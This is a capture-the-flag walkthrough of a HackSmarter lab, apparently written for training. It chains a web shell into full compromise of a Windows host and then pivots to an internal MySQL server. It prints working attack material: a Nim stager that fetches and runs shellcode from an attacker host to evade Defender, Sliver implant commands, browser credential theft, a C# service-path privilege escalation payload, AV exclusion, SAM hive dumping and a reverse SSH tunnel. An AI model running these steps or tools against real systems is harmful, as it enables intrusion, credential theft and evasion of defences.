# Staged

> [!NOTE]
> - **Platform:** HackSmarter Labs
> - **Difficulty:** Medium
> - **OS:** Windows (web.hacksmarter) / Linux (sqlsrv.hacksmarter)
> - **Key Topics:** Sliver C2, Shellcode Staging, Browser Credential Extraction, Unquoted Service Path, GodPotato, SAM/SECURITY Hive Dumping, SSH Pivoting

### Overview

This is a black-box penetration test against two hosts:

- **web.hacksmarter** - Public-facing Windows web server (initial access point). Windows Defender is enabled.
- **sqlsrv.hacksmarter** - Internal Linux MySQL database server.

The engagement is complete upon retrieving the final flag from `sqlsrv.hacksmarter`.

### Starting Point

Another operator already exploited a file upload vulnerability and provided a web shell:

```text
http://web.hacksmarter/hacksmarter/shell.php?cmd=whoami
```

## Reconnaissance

### Nmap Scan

I started with a full port scan of the web server:

```bash
$ nmap -p- -T4 -sC -sV -Pn web.hacksmarter -oN nmap_scan
```

```text
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3 PHP/8.0.30)
| http-title: Welcome to XAMPP
|_Requested resource was http://web.hacksmarter/dashboard/
443/tcp  open  ssl/http      Apache httpd 2.4.58 (OpenSSL/3.1.3 PHP/8.0.30)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: EC2AMAZ-IBNMCK4
|   Product_Version: 10.0.20348
5357/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

> [!NOTE]
> **Note:** The `-oN` flag saves output in normal format. The original used `-o` which is not a valid nmap flag.

Key findings:

- XAMPP stack on Windows (Apache + PHP 8.0.30)
- RDP enabled (port 3389)
- WinRM enabled (port 5985)

### Verifying Web Shell Access

I navigated to the web shell URL to confirm RCE:

![Web shell confirming command execution](../assets/staged/image-76.png)

## Initial Access - Sliver C2 Stager

Since Windows Defender is enabled, I needed to use a staged payload approach. The stager downloads shellcode into memory at runtime, making it harder for AV to detect.

> [!TIP]
> **What is a Stager?**
>
> A stager is a small payload that downloads and executes a larger payload (shellcode) in memory. This technique helps evade antivirus by keeping the malicious code off disk and fetching it dynamically at runtime.

### Step 1: Generate Shellcode and Start Listener

In Sliver C2, I generated shellcode and started an mTLS listener:

```text
sliver > generate --mtls 10.200.27.205:443 --os windows --arch amd64 --format shellcode --save /tmp/shell.bin

[*] Generating new windows/amd64 implant binary
[*] Symbol obfuscation is enabled
[*] Build completed in 34s
[*] Implant saved to /tmp/shell.bin

sliver > mtls -L 10.200.27.205 -l 443

[*] Starting mTLS listener ...
[*] Successfully started job #1
```

> [!TIP]
> **What is mTLS?**
>
> Mutual TLS (mTLS) is a two-way authentication protocol where both client and server verify each other's certificates. In C2 frameworks like Sliver, mTLS provides encrypted, authenticated communication that blends in with legitimate HTTPS traffic.

### Step 2: Create the Nim Stager

I compiled this Nim stager on a Windows VM. The stager fetches shellcode over HTTP and executes it in memory:

```nim
import winim/lean
import httpclient

func toByteSeq*(str: string): seq[byte] {.inline.} =
  @(str.toOpenArrayByte(0, str.high))

proc DownloadExecute(url: string): void =
  var client = newHttpClient()
  var response: string = client.getContent(url)

  var shellcode: seq[byte] = toByteSeq(response)
  let tProcess = GetCurrentProcessId()
  var pHandle: HANDLE = OpenProcess(PROCESS_ALL_ACCESS, FALSE, tProcess)
  defer: CloseHandle(pHandle)

  let rPtr = VirtualAllocEx(pHandle, NULL, cast[SIZE_T](len(shellcode)), 0x3000, PAGE_EXECUTE_READ_WRITE)
  copyMem(rPtr, addr shellcode[0], len(shellcode))

  let f = cast[proc() {.nimcall.}](rPtr)
  f()

when defined(windows):
  when isMainModule:
    DownloadExecute("http://10.200.27.205:8080/shell.bin")
```

> [!TIP]
> **Why Nim?**
>
> Nim compiles to native code and produces relatively small binaries. Its syntax differs significantly from C/C++, which can help evade signature-based detection that looks for common malware patterns. The `winim` library provides Windows API bindings.

Compile with:

```powershell
PS C:\> nim c -d:release --cpu:amd64 --os:windows stager.nim
```

![Nim stager compilation output](../assets/staged/image-77.png)

### Step 3: Transfer Stager to Attack Machine

I set up an SMB server to transfer the compiled stager:

```bash
$ impacket-smbserver sharename . -smb2support -username panos -password panos123
```

Then connected from Windows and copied the file:

![Transferring stager.exe via SMB](../assets/staged/image-78.png)

### Step 4: Host Payload Files

I moved the shellcode to my working directory and started an HTTP server:

```bash
$ mv /tmp/shell.bin .
$ python3 -m http.server 8080
```

### Step 5: Upload and Execute Stager

Using the web shell, I uploaded the stager with a URL-encoded PowerShell command:

```powershell
powershell -ep bypass -c "iwr -uri http://10.200.27.205:8080/stager.exe -outfile C:\xampp\htdocs\hacksmarter\uploads\stager.exe"
```

URL-encoded:

```text
powershell%20-ep%20bypass%20-c%20%22iwr%20-uri%20http://10.200.27.205:8080/stager.exe%20-outfile%20C:\xampp\htdocs\hacksmarter\uploads\stager.exe%22
```

![Stager uploaded successfully](../assets/staged/image-79.png)

I executed the stager through the web shell, which fetched the shellcode:

![HTTP server showing shell.bin download](../assets/staged/image-80.png)

And received a Sliver session:

![Sliver session established](../assets/staged/image-81.png)

## Credential Harvesting

Using SharpChrome from Sliver's armory, I extracted saved browser credentials:

```text
sliver (MYSTERIOUS_RECREATION) > sharpchrome logins /browser:Edge

[*] AES state key file : C:\Users\j.smith\AppData\Local\Microsoft\Edge\User Data\Local State

---  Credential (Path: C:\Users\j.smith\AppData\Local\Microsoft\Edge\User Data\Default\Login Data) ---

file_path,signon_realm,origin_url,date_created,times_used,username,password
...,https://hacksmarter.org/,https://hacksmarter.org/,...,b.morgan,[REDACTED]
```

> [!TIP]
> **What is SharpChrome?**
>
> SharpChrome is a .NET tool that decrypts saved credentials from Chromium-based browsers (Chrome, Edge, Brave). It extracts the AES encryption key from the browser's Local State file and uses it to decrypt passwords stored in the Login Data SQLite database.

Credentials found: `b.morgan:[REDACTED]`

### RDP Access

With these credentials, I established an RDP session:

```bash
$ xfreerdp /u:b.morgan /p:'[REDACTED]' /v:web.hacksmarter
```

![RDP session as b.morgan](../assets/staged/image-82.png)

## Privilege Escalation

### Finding the Vulnerability

I enumerated for unquoted service paths:

```powershell
PS C:\> cmd /c 'wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v "\""'

Note Taking Service    NoteTakingSvc    C:\Program Files\Note Taking App\notes.exe    Auto
```

![Unquoted service path discovery](../assets/staged/image-83.png)

> [!TIP]
> **What is an Unquoted Service Path?**
>
> When a Windows service path contains spaces and is not enclosed in quotes, Windows searches for executables at each space boundary. For `C:\Program Files\Note Taking App\notes.exe`, Windows checks in order:
>
> 1. `C:\Program.exe`
> 2. `C:\Program Files\Note.exe`
> 3. `C:\Program Files\Note Taking.exe`
> 4. `C:\Program Files\Note Taking App\notes.exe`
>
> If we can write to one of these locations, we can place a malicious executable that runs with the service's privileges.

I confirmed write access to the directory:

```powershell
PS C:\> icacls "C:\Program Files\Note Taking App"
C:\Program Files\Note Taking App EC2AMAZ-IBNMCK4\b.morgan:(OI)(CI)(F)
```

The `(F)` indicates Full Control, meaning b.morgan can write to this directory.

### Exploiting the Service

I created a simple C# payload to add b.morgan to the local administrators group:

```csharp
using System;
using System.Diagnostics;

class Program
{
    static void Main()
    {
        try
        {
            ProcessStartInfo psi = new ProcessStartInfo();
            psi.FileName = "cmd.exe";
            psi.Arguments = "/c net localgroup administrators b.morgan /add";
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            psi.CreateNoWindow = true;
            psi.UseShellExecute = false;
            Process.Start(psi);
        }
        catch { }
    }
}
```

Compiled on the target using the built-in C# compiler:

```powershell
PS C:\> C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /out:"C:\Program Files\Note.exe" /target:winexe addtoadmin.cs
```

Triggered the service:

```powershell
PS C:\> sc.exe start NoteTakingSvc
```

Verified privilege escalation:

```powershell
PS C:\> net localgroup administrators

Alias name     administrators
Members
-------------------------------------------------------------------------------
Administrator
b.morgan
The command completed successfully.
```

## Dumping Credentials with GodPotato

I ran into issues with Windows Defender when trying to dump credentials directly. To work around this, I added an AV exclusion path (requires accepting UAC since b.morgan is now a local admin):

```powershell
PS C:\> Add-MpPreference -ExclusionPath "C:\Windows\Temp"
```

Downloaded GodPotato:

```powershell
PS C:\> iwr http://10.200.27.205:8080/GodPotato-NET4.exe -OutFile C:\Windows\Temp\gp.exe
```

> [!TIP]
> **What is GodPotato?**
>
> GodPotato exploits the SeImpersonatePrivilege (commonly held by service accounts and IIS/web application pools) to escalate to SYSTEM. It abuses Windows COM/DCOM authentication mechanisms to trick the system into authenticating as SYSTEM, then impersonates that token. It works on modern Windows versions where older potato exploits (JuicyPotato, PrintSpoofer) have been patched.

Verified SYSTEM access:

```powershell
PS C:\> C:\Windows\Temp\gp.exe -cmd "whoami"
nt authority\system
```

![GodPotato confirming SYSTEM access](../assets/staged/image-84.png)

### Extracting SAM/SECURITY Hives

I used esentutl (a legitimate Windows binary) to copy protected registry hives:

> [!TIP]
> **What is a LOLBIN?**
>
> Living Off The Land Binaries (LOLBINs) are legitimate, signed Windows executables that can be abused for malicious purposes. Using native tools helps evade detection since they are trusted by the OS and security software. `esentutl.exe` is the Extensible Storage Engine utility, normally used for database operations, but its `/y /vss` flags allow copying locked files via Volume Shadow Copy.

```powershell
PS C:\> C:\Windows\Temp\gp.exe -cmd "esentutl.exe /y /vss C:\Windows\System32\config\SAM /d C:\Windows\Temp\sam"
PS C:\> C:\Windows\Temp\gp.exe -cmd "esentutl.exe /y /vss C:\Windows\System32\config\SYSTEM /d C:\Windows\Temp\sys"
PS C:\> C:\Windows\Temp\gp.exe -cmd "esentutl.exe /y /vss C:\Windows\System32\config\SECURITY /d C:\Windows\Temp\sec"
```

![Esentutl extracting registry hives](../assets/staged/image-85.png)

### Extracting Hashes

I transferred the hive files to my attack machine and used secretsdump:

```bash
$ impacket-secretsdump -system sys -sam sam -security sec LOCAL

[*] Target system bootKey: 0x...
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
j.smith:1002:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
b.morgan:1003:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
p.richardson:1006:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
```

> [!TIP]
> **What are SAM, SYSTEM, and SECURITY hives?**
>
> These are Windows registry hive files:
>
> - **SAM** (Security Account Manager) - Contains local user account password hashes
> - **SYSTEM** - Contains the bootkey needed to decrypt SAM hashes
> - **SECURITY** - Contains cached domain credentials and LSA secrets
>
> You need both SAM and SYSTEM together to extract usable NTLM hashes.

### Cracking Hashes

I cracked p.richardson's hash with hashcat:

```bash
$ hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt
```

```text
[REDACTED]:[REDACTED]
```

New credentials: `p.richardson:[REDACTED]`

## Pivoting to Internal Network

### Setting Up SSH Tunnel

I established a reverse SSH tunnel from the Windows box to create a SOCKS proxy. First, I started an SSH server on my attack machine on a non-standard port:

```bash
$ sudo systemctl start ssh
# Or use a custom port with: ssh -p 2222
```

Then from the Windows target:

```powershell
> ssh -N -R 1080 kali@10.200.27.205 -p 2222
```

![SSH tunnel established](../assets/staged/image-86.png)

> [!TIP]
> **What is a Reverse SSH Tunnel?**
>
> A reverse SSH tunnel creates an outbound connection from the target network back to your attack machine. The `-N` flag means no remote command (just forwarding), and `-R 1080` opens port 1080 on your attack machine as a SOCKS proxy. All traffic sent to localhost:1080 gets forwarded through the compromised Windows host to reach internal systems that are otherwise inaccessible.

### Configuring Proxychains

I added the SOCKS5 proxy to `/etc/proxychains4.conf`:

```text
[ProxyList]
socks5  127.0.0.1 1080
```

## Accessing the Database Server

Using the tunnel, I connected to the internal MySQL server with p.richardson's credentials:

```bash
$ proxychains mysql -h 10.1.193.157 -u p.richardson -p --skip-ssl
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.1.193.157:3306  ...  OK

Enter password: [REDACTED]

Welcome to the MariaDB monitor.
Server version: 10.6.22-MariaDB-0ubuntu0.22.04.1 Ubuntu 22.04

MariaDB [(none)]>
```

## Flag

I enumerated the database and retrieved the final flag:

```sql
MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| hacksmarter_db     |
| information_schema |
+--------------------+

MariaDB [(none)]> use hacksmarter_db;

MariaDB [hacksmarter_db]> show tables;
+--------------------------+
| Tables_in_hacksmarter_db |
+--------------------------+
| final_config             |
+--------------------------+

MariaDB [hacksmarter_db]> select * from final_config;
+----+-----------------+----------------------------------------+
| id | key_name        | key_value                              |
+----+-----------------+----------------------------------------+
|  1 | admin_api_token | FLAG{}                                 |
|  2 | system_status   | Operational                            |
+----+-----------------+----------------------------------------+
```

## Summary

This lab demonstrated a realistic penetration test engagement involving:

1. **Initial Access** - Leveraged an existing web shell to deploy a Nim-based Sliver C2 stager, bypassing Windows Defender through in-memory shellcode execution
2. **Credential Harvesting** - Extracted browser-saved passwords with SharpChrome from Sliver's armory
3. **Lateral Movement** - Used harvested credentials for RDP access as b.morgan
4. **Privilege Escalation** - Exploited an unquoted service path to gain local administrator privileges
5. **SYSTEM Access** - Used GodPotato to escalate from local admin to SYSTEM
6. **Credential Dumping** - Used esentutl (LOLBIN) to extract SAM/SECURITY hives and performed offline hash extraction with secretsdump
7. **Pivoting** - Set up a reverse SSH tunnel to access the internal network through a SOCKS proxy
8. **Objective Completion** - Accessed the internal MySQL database with cracked credentials and retrieved the final flag

### Key Techniques

| Phase | Technique | Tool/Method |
| --- | --- | --- |
| Initial Access | Staged Payload | Nim stager + Sliver shellcode |
| Credential Access | Browser Credential Theft | SharpChrome |
| Privilege Escalation | Unquoted Service Path | Custom C# binary |
| Privilege Escalation | Token Impersonation | GodPotato |
| Credential Access | Registry Hive Dumping | esentutl (LOLBIN) |
| Credential Access | Offline Hash Extraction | impacket-secretsdump |
| Pivoting | Dynamic Port Forwarding | Reverse SSH tunnel |

### Attack Chain Summary

```text
Web Shell (provided by prior operator)
    |
    v
Nim Stager + Sliver C2 --> Session as j.smith (IIS AppPool)
    |
    v
SharpChrome --> b.morgan browser credentials extracted
    |
    v
RDP as b.morgan --> Interactive access
    |
    v
Unquoted Service Path --> b.morgan added to local Administrators
    |
    v
GodPotato --> SYSTEM access
    |
    v
SAM/SECURITY Hive Dump --> p.richardson hash cracked
    |
    v
Reverse SSH Tunnel --> SOCKS proxy to internal network
    |
    v
MySQL Access (sqlsrv.hacksmarter) --> Final Flag Retrieved
```

*Walkthrough by Zerotrace | HackSmarter Labs*
